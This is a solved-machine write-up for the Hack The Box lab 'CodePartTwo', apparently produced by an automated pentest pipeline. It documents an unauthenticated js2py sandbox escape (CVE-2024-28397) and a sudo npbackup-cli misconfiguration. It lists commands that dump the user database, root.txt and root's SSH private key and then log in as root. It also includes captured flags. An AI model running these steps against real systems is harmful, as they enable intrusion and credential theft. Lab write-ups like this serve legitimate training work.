# CodePartTwo (HTB machine 692)

- **Difficulty** 32 (Easy), Linux
- **Started** 2026-11-26T09:55:47Z, IP `10.129.137.136`
- **ArTeX task** 23
- **User flag** `480d8fc02e5989ee6b8c5ed90fb2c8e9` — accepted
- **Root flag** `58e4929ad556a9e9954d86126bce7ff9` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 93 blobs referencing `10.129.137.136`.
- ArTeX task `23`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — js2py 0.74 sandbox escape (CVE-2024-28397) in /run_code -> RCE as app (finding #42, `code-injection / sandbox escape`)
  - **high** — marco sudo NOPASSWD npbackup-cli with attacker-controlled config -> root file read (root.txt, PRIVATE KEY) (finding #43, `privilege escalation (sudo misconfiguration)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.136, port 8000 (gunicorn 20.0.4 serving Flask), host codeparttwo (finding #42)
- Interface: POST /run_code, JSON parameter code (also attributed in the finding to assets 240/242) (finding #42)
- Component: js2py==0.74 (per requirements.txt; js2py is imported and js2py.disable_pyimport() is called at startup in app.py) (finding #42)
- Execution context: OS user app (uid 1001), working directory /home/app/app, writable by app (finding #42)
- Authentication: none required on /run_code (unlike /save_code, /dashboard, /delete_code) (finding #42)
- Asset: 10.129.137.136 (host codeparttwo), SSH :22 and the Gunicorn app on :8000. (finding #43)
- Affected principal: user marco (uid=1000, groups marco, backups). (finding #43)
- Affected interface: sudoers rule (ALL : ALL) NOPASSWD: /usr/local/bin/npbackup-cli and the program's -c/--config, -b/--backup, --dump options. (finding #43)
- Software: npbackup 3.0.1 (conf_version: 3.0.1), Python 3.8 dist-packages; wrapper /usr/local/bin/npbackup-cli; user config /home/marco/npbackup.conf (repo default, is_protected: false). (finding #43)
- Additional same-root-cause artifacts observed (not separately exploitable here): /opt/npbackup-cli (mode 0750 root:backups, unreadable by the app user) and /usr/bin/npbackup-cli; /etc/systemd/system/cleanup_conf.service runs /root/scripts/cleanup_conf.sh every 3 s to restore the original npbackup config but does not prevent a private copy in /home/marco. (finding #43)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #42 (critical, `code-injection / sandbox escape`) — js2py 0.74 sandbox escape (CVE-2024-28397) in /run_code -> RCE as app**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.136, port 8000 (gunicorn 20.0.4 serving Flask), host codeparttwo (2) Interface: POST /run_code, JSON parameter code (also attributed in the finding to assets 240/242) (3) Component: js2py==0.74 (per requirements.txt; js2py is imported and js2py.disable_pyimport() is called at startup in app.py) (4) Execution context: OS user app (uid 1001), working directory /home/app/app, writable by app (5) Authentication: none required on /run_code (unlike /save_code, /dashboard, /delete_code)
- **Attack path:** The Flask application at http://10.129.137.136:8000 exposes POST /run_code, which passes the JSON body field code straight into js2py.eval_js() on js2py 0.74. That version is vulnerable to CVE-2024-28397: the JS-to-Python bridge leaks live Python objects, so a JavaScript payload can walk the CPython object model to subprocess.Popen and run arbitrary shell commands. The call is unauthenticated — no session, cookie or account is required.
- **Key reproduction steps:** (1) Confirm the endpoint is up and anonymous (no cookie needed): curl -sS --noproxy '*' -i http://10.129.137.136:8000/ | head -5 (2) Confirm pyimport (the intended sandbox primitive) is blocked but evaluation works: curl -sS --noproxy '*' -X POST http://10.129.137.136:8000/run_code \ (3) Send the escape payload (full code in PoC below) and observe the command output returned in the JSON response: python3 run.py 'id; hostname; ls -la /home' # -> OK:uid=1001(app) gid=1001(app) groups=1001(app)\ncodeparttwo\ntotal 16 ... (4) Read the application source and the user database: python3 run.py 'cat /home/app/app/app.py' python3 run.py 'python3 -c "import sqlite3;c=sqlite3.connect(\"/home/app/app/instance/users.db\");[print(r) for r in c.execute(\"select * from user\")]"'

**Finding #43 (high, `privilege escalation (sudo misconfiguration)`) — marco sudo NOPASSWD npbackup-cli with attacker-controlled config -> root file read (root.txt, PRIVATE KEY)**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.136 (host codeparttwo), SSH :22 and the Gunicorn app on :8000. (2) Affected principal: user marco (uid=1000, groups marco, backups). (3) Affected interface: sudoers rule (ALL : ALL) NOPASSWD: /usr/local/bin/npbackup-cli and the program's -c/--config, -b/--backup, --dump options. (4) Software: npbackup 3.0.1 (conf_version: 3.0.1), Python 3.8 dist-packages; wrapper /usr/local/bin/npbackup-cli; user config /home/marco/npbackup.conf (repo default, is_protected: false). (5) Additional same-root-cause artifacts observed (not separately exploitable here): /opt/npbackup-cli (mode 0750 root:backups, unreadable by the app user) and /usr/bin/npbackup-cli; /etc/systemd/system/cleanup_conf.service runs /root/scripts/cleanup_conf.sh every 3 s to restore the original npbackup config but does not prevent a private copy in /home/marco.
- **Attack path:** User marco on 10.129.137.136 may run /usr/local/bin/npbackup-cli as any user (ALL) without a password, and npbackup 3.0.1 accepts a completely user-controlled -c <config> file. By copying npbackup.conf, replacing the backup source path /home/app/app/ with /root, running a backup, and then using npbackup's --dump subcommand, the tool (running as root) returns the contents of arbitrary root-only files. Root root.txt and /root/.ssh/id_rsa were both extracted, and the dumped key was used to log in over SSH as root.
- **Key reproduction steps:** (1) Confirm the sudo rule: sudo -l → (ALL : ALL) NOPASSWD: /usr/local/bin/npbackup-cli (2) As marco, copy his config and repoint the backup source from the application directory to /root (the encrypted repo_uri/repo_password tokens are inherited, so the existing repository stays usable): cd /home/marco && sed 's | /home/app/app/ | /root | g' npbackup.conf > test.conf Verify test.conf now contains paths: / - /root under repos.default.backup_opts. (3) Run the backup as root through sudo: sudo -n /usr/local/bin/npbackup-cli -c /home/marco/test.conf -b → snapshot 21131a1b saved (a "smaller than minimum backup size" error is printed but the snapshot exists). (4) Read arbitrary root files from the snapshot: sudo -n /usr/local/bin/npbackup-cli -c /home/marco/test.conf --dump /root/root.txt → <hex omitted> sudo -n /usr/local/bin/npbackup-cli -c /home/marco/test.conf --dump /root/.ssh/id_rsa → private-key header ... (5) Use the dumped key to authenticate as root: ssh -i root_id_rsa root@10.129.137.136 'id; cat /root/root.txt' → uid=0(root) gid=0(root) groups=0(root) and the same root.txt value. The reproduction steps are the PoC; a self-contained scripted version is in the next section.
- **Outcome / measured impact:** 2 of 2 targeted root-only files were read as root: /root/root.txt (returned <hex omitted>, identical to the value later read by an SSH session running as root) and /root/.ssh/id_rsa (returned a valid private-key header that authenticated as root). 1 of 1 attacker-controlled configs was accepted and produced a successful snapshot (snapshot 21131a1b saved) covering /root (15 files, 197.660 KiB, 8 directories). 1 of 1 defense gates was ineffective: the configured minimum_backup_size_error: 10 MiB raised ERROR :: Backup is smaller than configured minmium backup size / Operation finished with failure, yet the snapshot was still written to the repository and --dump worked — the "error" state did not block impact. 1 of 1 root SSH logins with the dumped key succeeded: uid=0(root) gid=0(root) groups=0(root). Proof basis: executed live against the target (commands executed through paramiko over SSH; no lab simulation).

### Privilege escalation

- **Finding #43 (high) — marco sudo NOPASSWD npbackup-cli with attacker-controlled config -> root file read (root.txt, PRIVATE KEY):** User marco on 10.129.137.136 may run /usr/local/bin/npbackup-cli as any user (ALL) without a password, and npbackup 3.0.1 accepts a completely user-controlled -c <config> file. By copying npbackup.conf, replacing the backup source path /home/app/app/ with /root, running a backup, and then using npbackup's --dump subcommand, the tool (running as root) returns the contents of arbitrary root-only files. Root root.txt and /root/.ssh/id_rsa were both extracted, and the dumped key was used to log in over SSH as root.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 692).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=23` has status `done`, completed `2026-11-26T10:05:07.05793+00:00`.
- Findings recorded for this task: 2 (finding IDs #42, #43).

### Source references

- Queue entry: `notes/queue.json` (id 692, slug `codeparttwo-692`, state `solved`, retired `true`).
- Task record: `data/tasks/23/` (265 files; task name `HTB CodePartTwo (10.129.137.136)`).
- Local ARTEX task DB findings: #42, #43.
- Captured transcripts: `data/transcripts/conv-43.jsonl`, `data/transcripts/conv-44.jsonl`, `data/transcripts/exp23-planner.jsonl`, `data/transcripts/exp23-worker-i310.jsonl`, `data/transcripts/exp23-worker-i317.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 93 blobs referencing `10.129.137.136`.
- Historical ARTEX run log: `.work/logs/box-692.log` (main checkout).
